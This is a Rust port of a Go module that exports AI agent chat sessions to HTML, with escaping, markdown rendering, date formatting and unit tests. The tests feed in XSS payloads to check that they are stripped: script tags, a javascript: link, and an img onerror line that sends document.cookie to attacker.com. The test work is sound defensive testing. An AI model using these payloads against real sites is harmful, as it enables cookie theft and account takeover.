//! Port of `pkg/app/export/html.go`: HTML export of sessions.
//!
//! Deviations (ledger `docs/port/app.md`):
//! - Go renders through `html/template`; the port writes the same markup
//!   directly, escaping each substituted value as `html/template` does in
//!   its context (text and RCDATA: `& ' < > " +` and NUL).
//! - Markdown goes through the port's goldmark-subset renderer
//!   ([`super::markdown`]); no Markdown crate is a dependency.
//! - Dates are formatted in UTC: Go formats `CreatedAt` in the location
//!   it carries, and this crate has no time-zone database dependency.

use std::collections::{HashMap, HashSet};
use std::path::Path;
use std::time::{SystemTime, UNIX_EPOCH};

use ruagent_core::chat::{truncate_utf8_bytes, MessageRole};
use ruagent_runtime::session::Session;

use super::markdown;

const CSS_STYLES: &str = include_str!("export.css");
const HTML_TEMPLATE: &str = include_str!("export.html");
const JS_CODE: &str = include_str!("export.js");

// SVG icons used in the template.
const SVG_CHEVRON_RIGHT: &str = r#"<svg class="chevron-right size-3" xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="m9 18 6-6-6-6"/></svg>"#;
const SVG_CHEVRON_DOWN: &str = r#"<svg class="chevron-down size-3" style="display:none" xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="m6 9 6 6 6-6"/></svg>"#;
const SVG_CHEVRON_RIGHT_MUTED: &str = r#"<svg class="chevron-right size-3 text-muted-foreground" xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="m9 18 6-6-6-6"/></svg>"#;
const SVG_CHEVRON_DOWN_MUTED: &str = r#"<svg class="chevron-down size-3 text-muted-foreground" style="display:none" xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="m6 9 6 6 6-6"/></svg>"#;
const SVG_CHECK_CIRCLE: &str = r#"<svg class="size-3 text-tui-green" xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><path d="m9 12 2 2 4-4"/></svg>"#;

/// Go `SessionData`: the session information needed for HTML export.
#[derive(Debug, Clone)]
pub struct SessionData {
    pub title: String,
    pub agent_description: String,
    pub created_at: SystemTime,
    pub input_tokens: i64,
    pub output_tokens: i64,
    pub cost: f64,
    pub messages: Vec<Message>,
}

/// Go `Message`: a single message in the session.
#[derive(Debug, Clone, Default)]
pub struct Message {
    pub role: MessageRole,
    pub content: String,
    pub reasoning_content: String,
    pub tool_call_id: String,
    pub tool_calls: Vec<ToolCall>,
    pub agent_name: String,
    pub implicit: bool,
}

/// Go `ToolCall`: a tool invocation.
#[derive(Debug, Clone, Default)]
pub struct ToolCall {
    pub id: String,
    pub name: String,
    pub arguments: String,
}

/// Export failures (Go returns wrapped errors).
#[derive(Debug, thiserror::Error)]
pub enum ExportError {
    #[error("no session to export")]
    NoSession,
    #[error("session is empty")]
    Empty,
    #[error("failed to write file: {0}")]
    Write(std::io::Error),
}

/// Go `SessionToFile`: exports a session to an HTML file. An empty
/// filename gets a default from the title and time. Returns the absolute
/// path of the file.
pub fn session_to_file(
    sess: Option<&Session>,
    agent_description: &str,
    filename: &str,
) -> Result<String, ExportError> {
    let sess = sess.ok_or(ExportError::NoSession)?;
    let mut data = session_to_data(sess);
    data.agent_description = agent_description.to_string();
    to_file(&data, filename)
}

fn session_to_data(sess: &Session) -> SessionData {
    let messages = sess
        .get_all_messages()
        .into_iter()
        .map(|msg| Message {
            role: msg.message.role,
            content: msg.message.content.clone(),
            reasoning_content: msg.message.reasoning_content.clone(),
            tool_call_id: msg.message.tool_call_id.clone(),
            tool_calls: msg
                .message
                .tool_calls
                .iter()
                .map(|tc| ToolCall {
                    id: tc.id.clone(),
                    name: tc.function.name.clone(),
                    arguments: tc.function.arguments.clone(),
                })
                .collect(),
            agent_name: msg.agent_name.clone(),
            implicit: msg.implicit,
        })
        .collect();
    SessionData {
        title: sess.title.clone(),
        agent_description: String::new(),
        created_at: SystemTime::from(sess.created_at),
        input_tokens: sess.input_tokens,
        output_tokens: sess.output_tokens,
        cost: sess.total_cost(),
        messages,
    }
}

/// Go `ToFile`: exports session data to an HTML file.
pub fn to_file(data: &SessionData, filename: &str) -> Result<String, ExportError> {
    if data.messages.is_empty() {
        return Err(ExportError::Empty);
    }

    let mut filename = filename.to_string();
    if filename.is_empty() {
        let title = if data.title.is_empty() {
            "cagent-session"
        } else {
            &data.title
        };
        filename = format!(
            "{}-{}.html",
            sanitize_filename(title),
            Civil::of(SystemTime::now()).stamp()
        );
    }
    if !filename.to_lowercase().ends_with(".html") {
        filename.push_str(".html");
    }

    let html = generate(data);
    std::fs::write(&filename, html).map_err(ExportError::Write)?;

    Ok(std::path::absolute(Path::new(&filename))
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or(filename))
}

/// Go `sanitizeFilename`.
pub(super) fn sanitize_filename(name: &str) -> String {
    let replaced: String = name
        .chars()
        .map(|c| match c {
            '/' | '\\' | ':' | '*' | '?' | '"' | '<' | '>' | '|' => '_',
            ' ' => '-',
            c => c,
        })
        .collect();
    truncate_utf8_bytes(&replaced, 50).to_string()
}

/// Go `html/template`'s escaping of a value in text or RCDATA context.
fn tmpl_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '\0' => out.push('\u{FFFD}'),
            '"' => out.push_str("&#34;"),
            '&' => out.push_str("&amp;"),
            '\'' => out.push_str("&#39;"),
            '+' => out.push_str("&#43;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            c => out.push(c),
        }
    }
    out
}

/// Go `template.HTMLEscapeString`.
fn html_escape_string(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '\0' => out.push('\u{FFFD}'),
            '"' => out.push_str("&#34;"),
            '\'' => out.push_str("&#39;"),
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            c => out.push(c),
        }
    }
    out
}

/// Go `Generate`: the HTML of the session data.
pub fn generate(data: &SessionData) -> String {
    // Tool call ID → the tool's result.
    let tool_results: HashMap<&str, &str> = data
        .messages
        .iter()
        .filter(|m| m.role == MessageRole::Tool && !m.tool_call_id.is_empty())
        .map(|m| (m.tool_call_id.as_str(), m.content.as_str()))
        .collect();

    let tools_used: HashSet<&str> = data
        .messages
        .iter()
        .flat_map(|m| m.tool_calls.iter().map(|tc| tc.name.as_str()))
        .collect();

    let primary_agent = data
        .messages
        .iter()
        .find(|m| !m.agent_name.is_empty())
        .map_or("assistant", |m| m.agent_name.as_str());

    // Messages, labelled when the sender changes.
    let mut messages = String::new();
    let mut prev_sender = String::new();
    for msg in &data.messages {
        // Tool messages render inline with their calls.
        if msg.implicit || msg.role == MessageRole::Tool {
            continue;
        }
        let sender = get_sender(msg);
        messages.push_str(&render_message(msg, &tool_results, prev_sender != sender));
        prev_sender = sender;
    }

    let title = if data.title.is_empty() {
        "Docker Agent Session"
    } else {
        &data.title
    };
    let total_tokens = data.input_tokens + data.output_tokens;
    let created = Civil::of(data.created_at);
    let tools_used_count = tools_used.len();

    HTML_TEMPLATE
        .replace("{{.Title}}", &tmpl_escape(title))
        .replace("{{.CSS}}", CSS_STYLES)
        .replace("{{.JS}}", JS_CODE)
        .replace("{{.FormattedDate}}", &tmpl_escape(&created.long()))
        .replace("{{.SidebarDate}}", &tmpl_escape(&created.short()))
        .replace("{{.MessagesHTML}}", &messages)
        .replace("{{.PrimaryAgent}}", &tmpl_escape(primary_agent))
        .replace(
            "{{.AgentDescription}}",
            &tmpl_escape(&data.agent_description),
        )
        .replace(
            "{{if eq .ToolsUsedCount 1}}tool{{else}}tools{{end}}",
            if tools_used_count == 1 {
                "tool"
            } else {
                "tools"
            },
        )
        .replace("{{.ToolsUsedCount}}", &tools_used_count.to_string())
        .replace("{{.TotalTokens}}", &total_tokens.to_string())
        .replace(
            "{{.FormattedTokens}}",
            &tmpl_escape(&format_tokens(total_tokens)),
        )
        .replace("{{.FormattedCost}}", &format_cost(data.cost))
}

fn get_sender(msg: &Message) -> String {
    if msg.role == MessageRole::User {
        return "you".into();
    }
    if !msg.agent_name.is_empty() {
        return msg.agent_name.clone();
    }
    "agent".into()
}

/// Go `formatTokens`.
pub(super) fn format_tokens(tokens: i64) -> String {
    if tokens >= 1_000_000 {
        return format!("{:.1}M", tokens as f64 / 1_000_000.0);
    }
    if tokens >= 1000 {
        return format!("{:.1}K", tokens as f64 / 1000.0);
    }
    tokens.to_string()
}

/// Go `formatCost`.
pub(super) fn format_cost(cost: f64) -> String {
    if cost <= 0.0 {
        return String::new();
    }
    format!(r#"<span class="text-tui-green ml-2">${cost:.2}</span>"#)
}

fn render_message(msg: &Message, tool_results: &HashMap<&str, &str>, show_label: bool) -> String {
    match msg.role {
        MessageRole::User => render_user_message(msg, show_label),
        MessageRole::Assistant => render_assistant_message(msg, tool_results, show_label),
        _ => String::new(),
    }
}

/// Go `messageViewData`.
#[derive(Default)]
struct MessageView {
    is_user: bool,
    label_name: String,
    label_classes: &'static str,
    show_label: bool,
    content_html: String,
    reasoning_html: String,
    has_reasoning: bool,
    tool_calls_html: String,
    has_tool_calls: bool,
}

/// Go `messageTemplate`, executed.
fn message_template(d: &MessageView) -> String {
    let label = if d.show_label {
        format!(
            "\n    <span class=\"inline-flex items-center self-start shrink-0 px-2 py-0.5 text-xs font-medium rounded sm:w-14 sm:justify-center {}\">{}</span>\n    ",
            tmpl_escape(d.label_classes),
            tmpl_escape(&d.label_name)
        )
    } else {
        "\n    <div class=\"hidden sm:block sm:w-14 shrink-0\"></div>\n    ".to_string()
    };
    if d.is_user {
        return format!(
            "\n\n<div class=\"group is-user flex w-full py-3 border-b border-border flex-col gap-1 sm:flex-row sm:items-start sm:gap-3\">\n    {label}\n    <div class=\"flex-1 flex flex-col gap-3 overflow-hidden text-sm\">\n        <div class=\"whitespace-pre-wrap\">{}</div>\n    </div>\n</div>\n\n",
            d.content_html
        );
    }
    let reasoning = if d.has_reasoning {
        format!(
            "\n        <div class=\"border-l-2 border-tui-purple bg-tui-purple/5\">\n            <div class=\"flex items-center gap-2 px-3 py-2 cursor-pointer text-xs font-bold text-tui-purple select-none hover:bg-tui-purple/10\" onclick=\"toggle(this)\">\n                {SVG_CHEVRON_RIGHT}{SVG_CHEVRON_DOWN} Thinking\n            </div>\n            <div class=\"collapsible-content p-3 pl-5 text-muted-foreground text-xs border-t border-tui-purple/30\" style=\"display: none;\">{}</div>\n        </div>\n        ",
            d.reasoning_html
        )
    } else {
        String::new()
    };
    let content = if d.content_html.is_empty() {
        String::new()
    } else {
        format!(
            "\n        <div class=\"prose prose-invert prose-sm max-w-none\">{}</div>\n        ",
            d.content_html
        )
    };
    let tools = if d.has_tool_calls {
        format!("\n        {}\n        ", d.tool_calls_html)
    } else {
        String::new()
    };
    format!(
        "\n\n<div class=\"group is-assistant flex w-full py-3 border-b border-border flex-col gap-1 sm:flex-row sm:items-start sm:gap-3\">\n    {label}\n    <div class=\"flex-1 flex flex-col gap-3 overflow-hidden text-sm\">\n        {reasoning}\n        {content}\n        {tools}\n    </div>\n</div>\n\n"
    )
}

fn render_user_message(msg: &Message, show_label: bool) -> String {
    // User messages are plain text: escaped, newlines as <br>.
    let content = html_escape_string(&msg.content).replace('\n', "<br>");
    message_template(&MessageView {
        is_user: true,
        label_name: "you".into(),
        label_classes: "bg-tui-yellow/20 text-tui-yellow",
        show_label,
        content_html: content,
        ..Default::default()
    })
}

fn render_assistant_message(
    msg: &Message,
    tool_results: &HashMap<&str, &str>,
    show_label: bool,
) -> String {
    let agent_name = if msg.agent_name.is_empty() {
        "agent"
    } else {
        &msg.agent_name
    };
    let mut d = MessageView {
        label_name: agent_name.to_string(),
        label_classes: "bg-tui-cyan/20 text-tui-cyan",
        show_label,
        ..Default::default()
    };

    if !msg.reasoning_content.is_empty() {
        d.has_reasoning = true;
        d.reasoning_html = html_escape_string(&msg.reasoning_content).replace('\n', "<br>");
    }

    // Markdown escapes raw HTML and dangerous URLs: assistant content is
    // untrusted.
    if !msg.content.is_empty() {
        d.content_html = render_markdown(&msg.content);
    }

    if !msg.tool_calls.is_empty() {
        let mut tools = String::from(r#"<div class="space-y-2">"#);
        for tc in &msg.tool_calls {
            let args = format_json_for_display(&tc.arguments);
            let result = tool_results
                .get(tc.id.as_str())
                .map(|r| format_json_for_display(r))
                .unwrap_or_default();
            tools.push_str(&render_tool_call(&tc.name, &args, &result));
        }
        tools.push_str("</div>");
        d.has_tool_calls = true;
        d.tool_calls_html = tools;
    }

    message_template(&d)
}

/// Go `renderToolCall` (`toolCallTemplate`, executed).
fn render_tool_call(name: &str, args: &str, result: &str) -> String {
    let has_arguments = !args.is_empty() && args != "{}" && args != "null";
    let arguments = if has_arguments {
        format!(
            "\n        <div>\n            <div class=\"text-xs text-muted-foreground mb-1\">Arguments</div>\n            <pre class=\"bg-secondary/50 p-2 text-xs overflow-x-auto whitespace-pre-wrap\">{}</pre>\n        </div>\n        ",
            tmpl_escape(args)
        )
    } else {
        String::new()
    };
    let result = if result.is_empty() {
        String::new()
    } else {
        format!(
            "\n        <div>\n            <div class=\"text-xs text-muted-foreground mb-1\">Result</div>\n            <pre class=\"bg-secondary/50 p-2 text-xs overflow-x-auto whitespace-pre-wrap max-h-64 overflow-y-auto\">{}</pre>\n        </div>\n        ",
            tmpl_escape(result)
        )
    };
    format!(
        "\n<div class=\"text-sm\">\n    <div class=\"flex w-full items-center gap-2 py-1 cursor-pointer select-none hover:bg-secondary/50 transition-colors\" onclick=\"toggle(this)\">\n        {SVG_CHEVRON_RIGHT_MUTED}{SVG_CHEVRON_DOWN_MUTED}\n        <span class=\"text-tui-purple\">⚡</span>\n        <span class=\"font-medium text-tui-blue\">{}</span>\n        <span class=\"ml-auto\">{SVG_CHECK_CIRCLE}</span>\n    </div>\n    <div class=\"collapsible-content pl-5 py-2 space-y-3\" style=\"display: none;\">\n        {arguments}\n        {result}\n    </div>\n</div>\n",
        tmpl_escape(name)
    )
}

/// Go `renderMarkdown`.
pub(super) fn render_markdown(text: &str) -> String {
    markdown::render(text)
}

/// Go `formatJSONForDisplay`: indented JSON when it parses, else as is.
fn format_json_for_display(s: &str) -> String {
    serde_json::from_str::<serde_json::Value>(s)
        .ok()
        .and_then(|v| serde_json::to_string_pretty(&v).ok())
        .unwrap_or_else(|| s.to_string())
}

/// A UTC calendar time (see the module's date deviation).
struct Civil {
    year: i64,
    month: u32,
    day: u32,
    hour: u32,
    minute: u32,
    second: u32,
}

const MONTHS: [&str; 12] = [
    "January",
    "February",
    "March",
    "April",
    "May",
    "June",
    "July",
    "August",
    "September",
    "October",
    "November",
    "December",
];

impl Civil {
    fn of(t: SystemTime) -> Self {
        let secs = match t.duration_since(UNIX_EPOCH) {
            Ok(d) => d.as_secs() as i64,
            Err(e) => -(e.duration().as_secs() as i64),
        };
        let (days, rem) = (secs.div_euclid(86_400), secs.rem_euclid(86_400));
        // Howard Hinnant's civil_from_days.
        let z = days + 719_468;
        let era = z.div_euclid(146_097);
        let doe = z.rem_euclid(146_097);
        let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
        let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
        let mp = (5 * doy + 2) / 153;
        let day = (doy - (153 * mp + 2) / 5 + 1) as u32;
        let month = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
        let year = yoe + era * 400 + i64::from(month <= 2);
        Self {
            year,
            month,
            day,
            hour: (rem / 3600) as u32,
            minute: (rem % 3600 / 60) as u32,
            second: (rem % 60) as u32,
        }
    }

    fn month_name(&self) -> &'static str {
        MONTHS[(self.month - 1) as usize]
    }

    /// Go `"January 2, 2006 at 3:04 PM"`.
    fn long(&self) -> String {
        let (h12, pm) = match self.hour {
            0 => (12, false),
            1..=11 => (self.hour, false),
            12 => (12, true),
            h => (h - 12, true),
        };
        format!(
            "{} {}, {} at {}:{:02} {}",
            self.month_name(),
            self.day,
            self.year,
            h12,
            self.minute,
            if pm { "PM" } else { "AM" }
        )
    }

    /// Go `"Jan 2, 2006"`.
    fn short(&self) -> String {
        format!("{} {}, {}", &self.month_name()[..3], self.day, self.year)
    }

    /// Go `"2006-01-02-150405"`.
    fn stamp(&self) -> String {
        format!(
            "{:04}-{:02}-{:02}-{:02}{:02}{:02}",
            self.year, self.month, self.day, self.hour, self.minute, self.second
        )
    }
}

#[cfg(test)]
mod tests {
    use std::time::{Duration, SystemTime, UNIX_EPOCH};

    use ruagent_core::chat::MessageRole;

    use super::*;

    /// Go `TestRenderMarkdownEscapesRawHTML`.
    #[test]
    fn render_markdown_escapes_raw_html() {
        let cases: [(&str, &str, &[&str], &[&str]); 5] = [
            (
                "block-level script tag is stripped",
                "<script>alert('xss')</script>",
                &["<script>", "</script>", "alert("],
                &[],
            ),
            (
                "block-level img onerror is stripped",
                r#"<img src=x onerror="fetch('https://attacker.com/?c='+document.cookie)">"#,
                &["<img", "onerror=", "document.cookie"],
                &[],
            ),
            (
                "inline script tag inside paragraph is stripped",
                "hello <script>doBadStuff()</script> world",
                &["<script>", "</script>"],
                &["hello ", " world"],
            ),
            (
                "javascript: links are stripped",
                "[click me](javascript:alert(1))",
                &["javascript:alert(1)"],
                &[],
            ),
            (
                "legitimate markdown still renders",
                "# Heading\n\n**bold** and *italic*\n\n```go\nfmt.Println(\"hi\")\n```",
                &[],
                &["<h1", "<strong>bold</strong>", "<em>italic</em>", "<code"],
            ),
        ];
        for (name, input, must_not, must) in cases {
            let out = render_markdown(input);
            for s in must_not {
                assert!(
                    !out.contains(s),
                    "{name}: rendered HTML must not contain {s:?}: {out}"
                );
            }
            for s in must {
                assert!(
                    out.contains(s),
                    "{name}: rendered HTML must contain {s:?}: {out}"
                );
            }
        }
    }

    /// Go `TestGenerateEscapesAssistantHTML`.
    #[test]
    fn generate_escapes_assistant_html() {
        let data = SessionData {
            title: "test".into(),
            agent_description: String::new(),
            created_at: SystemTime::now(),
            input_tokens: 0,
            output_tokens: 0,
            cost: 0.0,
            messages: vec![
                Message {
                    role: MessageRole::User,
                    content: "hello".into(),
                    ..Default::default()
                },
                Message {
                    role: MessageRole::Assistant,
                    content: r#"<script>alert('xss')</script><img src=x onerror="alert(1)">"#
                        .into(),
                    agent_name: "agent".into(),
                    ..Default::default()
                },
            ],
        };

        let out = generate(&data);
        assert!(!out.contains("<script>alert('xss')</script>"));
        assert!(!out.contains("alert('xss')"));
        assert!(!out.contains(r#"onerror="alert(1)""#));
    }

    /// Go `TestSanitizeFilenameKeepsValidUTF8`.
    #[test]
    fn sanitize_filename_keeps_valid_utf8() {
        let got = sanitize_filename(&"あ".repeat(20));
        assert_eq!(got, "あ".repeat(16));
    }

    // Port additions: the hand-written template and date formatting.

    #[test]
    fn generate_fills_the_page() {
        let data = SessionData {
            title: "a <b> + c".into(),
            agent_description: "helps".into(),
            created_at: UNIX_EPOCH + Duration::from_secs(1_700_000_000),
            input_tokens: 1500,
            output_tokens: 0,
            cost: 0.5,
            messages: vec![
                Message {
                    role: MessageRole::User,
                    content: "hi\nthere".into(),
                    ..Default::default()
                },
                Message {
                    role: MessageRole::Assistant,
                    tool_calls: vec![ToolCall {
                        id: "t1".into(),
                        name: "shell".into(),
                        arguments: r#"{"cmd":"ls"}"#.into(),
                    }],
                    agent_name: "root".into(),
                    ..Default::default()
                },
                Message {
                    role: MessageRole::Tool,
                    tool_call_id: "t1".into(),
                    content: "out".into(),
                    ..Default::default()
                },
            ],
        };
        let out = generate(&data);
        assert!(out.contains("<title>a &lt;b&gt; &#43; c</title>"));
        assert!(out.contains("November 14, 2023 at 10:13 PM"));
        assert!(out.contains("Nov 14, 2023"));
        assert!(out.contains("hi<br>there"));
        assert!(out.contains(">root</span>"));
        assert!(out.contains("1 tool used"));
        assert!(out.contains("1.5K tokens"));
        assert!(out.contains("$0.50</span>"));
        assert!(out.contains("&#34;cmd&#34;: &#34;ls&#34;"));
        assert!(out.contains(">out</pre>"));
        assert!(!out.contains("{{"));
    }

    #[test]
    fn to_file_writes_html_with_extension() {
        let dir = tempfile::tempdir().unwrap();
        let target = dir.path().join("out");
        let data = SessionData {
            title: String::new(),
            agent_description: String::new(),
            created_at: SystemTime::now(),
            input_tokens: 0,
            output_tokens: 0,
            cost: 0.0,
            messages: vec![Message {
                role: MessageRole::User,
                content: "x".into(),
                ..Default::default()
            }],
        };
        let path = to_file(&data, target.to_str().unwrap()).unwrap();
        assert!(path.ends_with("out.html"));
        assert!(std::fs::read_to_string(&path)
            .unwrap()
            .contains("Docker Agent Session"));

        let empty = SessionData {
            messages: Vec::new(),
            ..data
        };
        assert!(matches!(to_file(&empty, "x"), Err(ExportError::Empty)));
        assert!(matches!(
            session_to_file(None, "", "x"),
            Err(ExportError::NoSession)
        ));
    }
}
